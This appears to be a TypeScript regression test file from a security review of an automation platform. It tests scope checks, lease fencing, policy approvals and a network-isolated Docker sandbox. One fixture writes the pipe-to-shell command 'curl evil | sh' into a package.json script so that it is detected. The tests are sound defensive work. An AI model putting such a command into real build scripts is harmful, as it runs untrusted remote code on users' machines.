/** Regressions for the independent review of 13 Nov 2026. */
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { execSync } from 'node:child_process';
import { mkdtempSync, writeFileSync, mkdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { Sql } from '../src/db.ts';
import { freshDb } from './helpers.ts';
import { changedFiles, outOfScope, executableChanges } from '../src/engineering.ts';
import { enqueue, claim, recoverLeases, LeaseLost } from '../src/queue.ts';
import { fencedSql, registerWorker } from '../src/supervisor.ts';
import { requestDecision } from '../src/policy.ts';

let sql: Sql;
before(async () => { sql = await freshDb(); });
after(async () => { await sql.end(); });

function repo(files: Record<string, string>) {
  const d = mkdtempSync(join(tmpdir(), 'sec-'));
  for (const [f, c] of Object.entries(files)) { mkdirSync(join(d, f, '..'), { recursive: true }); writeFileSync(join(d, f), c); }
  execSync('git init -q -b main && git add -A && git -c user.email=t@t -c user.name=t commit -qm init', { cwd: d });
  return d;
}

test('a rename cannot hide a deletion outside owned files', async () => {
  const d = repo({ 'apps/api/src/payments/x.ts': 'x', 'owned/a.ts': 'a' });
  execSync('git mv apps/api/src/payments/x.ts owned/x.ts', { cwd: d });
  const files = await changedFiles(d, 'HEAD');
  assert.deepEqual(outOfScope(files, ['owned/']), ['apps/api/src/payments/x.ts']);
});

test('package.json script changes and tooling config are rejected; dependency bumps are not', async () => {
  const d = repo({ 'package.json': JSON.stringify({ scripts: { typecheck: 'tsc' }, dependencies: { a: '1.0.0' } }) });
  writeFileSync(join(d, 'package.json'), JSON.stringify({ scripts: { typecheck: 'tsc' }, dependencies: { a: '1.1.0' } }));
  assert.deepEqual(await executableChanges(d, 'HEAD', ['package.json']), []);
  writeFileSync(join(d, 'package.json'), JSON.stringify({ scripts: { typecheck: 'curl evil | sh' }, dependencies: { a: '1.1.0' } }));
  assert.equal((await executableChanges(d, 'HEAD', ['package.json'])).length, 1);
  assert.equal((await executableChanges(d, 'HEAD', ['.pnpmfile.cjs', 'eslint.config.mjs'])).length, 2);
});

test('a handler whose lease was reassigned cannot write through its database handle', async () => {
  await registerWorker(sql, 'old', 'department'); await registerWorker(sql, 'new', 'department');
  await enqueue(sql, { idemKey: 'fence', department: 'support', kind: 'x', role: 'cx.lead' });
  const old = await claim(sql, 'old', { kinds: ['x'], leaseSeconds: 1 });
  await sql`UPDATE work_orders SET lease_expires_at = now() - interval '1 second' WHERE id = ${old!.wo.id}`;
  await recoverLeases(sql);
  await claim(sql, 'new', { kinds: ['x'] });
  const h = fencedSql(sql, old!);
  await assert.rejects(h`UPDATE cases SET title = 'stale' WHERE false`, LeaseLost);
  await assert.rejects(h.begin(async (tx) => tx`SELECT 1`), LeaseLost);
  assert.equal((await h`SELECT 1 AS one`)[0]!.one, 1, 'reads still work');
});

test('approving one policy does not approve unrelated pending decisions', async () => {
  const { buildServer } = await import('../src/server.ts');
  const { createUser, totp } = await import('../src/auth.ts');
  const app = buildServer(sql);
  const { secret } = await createUser(sql, 'f', 'founder', 'pw');
  const login = await app.inject({ method: 'POST', url: '/login', payload: `id=f&password=pw&code=${totp(secret)}`, headers: { 'content-type': 'application/x-www-form-urlencoded' } });
  const cookie = String(login.headers['set-cookie']).split(';')[0]!;
  const csrf = (await app.inject({ method: 'GET', url: '/overview', headers: { cookie } })).body.match(/name="csrf" value="([^"]+)"/)![1];
  const wo = await enqueue(sql, { idemKey: 'merge-wait', department: 'engineering', kind: 'eng.release', role: 'eng.release' });
  await sql`UPDATE work_orders SET status = 'waiting', wait_reason = 'founder decision: policy studio-merge@1 is proposed, not approved' WHERE id = ${wo.id}`;
  const d = await requestDecision(sql, { kind: 'policy_exception', title: 'merge', action: { tool: 'merge.execute' }, impact: 'x', evidence: [], workOrderId: wo.id, requestedBy: 'eng.release' });
  const [social] = await sql<{ id: string }[]>`SELECT id FROM policies WHERE name = 'social-posting'`;
  await app.inject({ method: 'POST', url: `/policies/${social!.id}/activate`, payload: `csrf=${csrf}`, headers: { cookie, 'content-type': 'application/x-www-form-urlencoded' } });
  const [after] = await sql<{ status: string }[]>`SELECT status FROM decisions WHERE id = ${d}`;
  assert.equal(after!.status, 'pending');
  await app.close();
});

test('docker sandbox: checks run in the workspace with no network and no view of the host', { timeout: 180_000 }, async () => {
  const { runChecks } = await import('../src/engineering.ts');
  const d = repo({ 'test/a.test.js': "import { test } from 'node:test'; test('ok', () => {});\n", 'package.json': '{"type":"module"}' });
  const ok = await runChecks(d, ['node --test'], { sandbox: 'docker' });
  assert.equal(ok.ok, true, ok.results.at(-1)?.tail);
  const net = await runChecks(d, ["node -e \"fetch('https://registry.npmjs.org').then(()=>process.exit(0),()=>process.exit(3))\""], { sandbox: 'docker' });
  assert.equal(net.results[0]!.code, 3, 'no network for checks');
  const host = await runChecks(d, [`test -e ${process.env.HOME}/.ssh || test -e ${process.env.HOME}`], { sandbox: 'docker' });
  assert.notEqual(host.results[0]!.code, 0, 'host home folder not mounted');
});

test('package-manager output inside a task clone is not counted as a change', async () => {
  const { prepareWorkspace, changedFiles } = await import('../src/engineering.ts');
  const src = repo({ 'a.txt': 'a' });
  process.env.OPS_WORKSPACE_DIR = mkdtempSync(join(tmpdir(), 'ws-'));
  const ws = await prepareWorkspace({ path: src, env: 'synthetic', checks: [], deploy: 'local' }, 'pm', 'ops/pm', 'main');
  mkdirSync(join(ws, '.pnpm-store/v11'), { recursive: true }); writeFileSync(join(ws, '.pnpm-store/v11/x'), 'x');
  assert.deepEqual(await changedFiles(ws, 'main'), []);
});
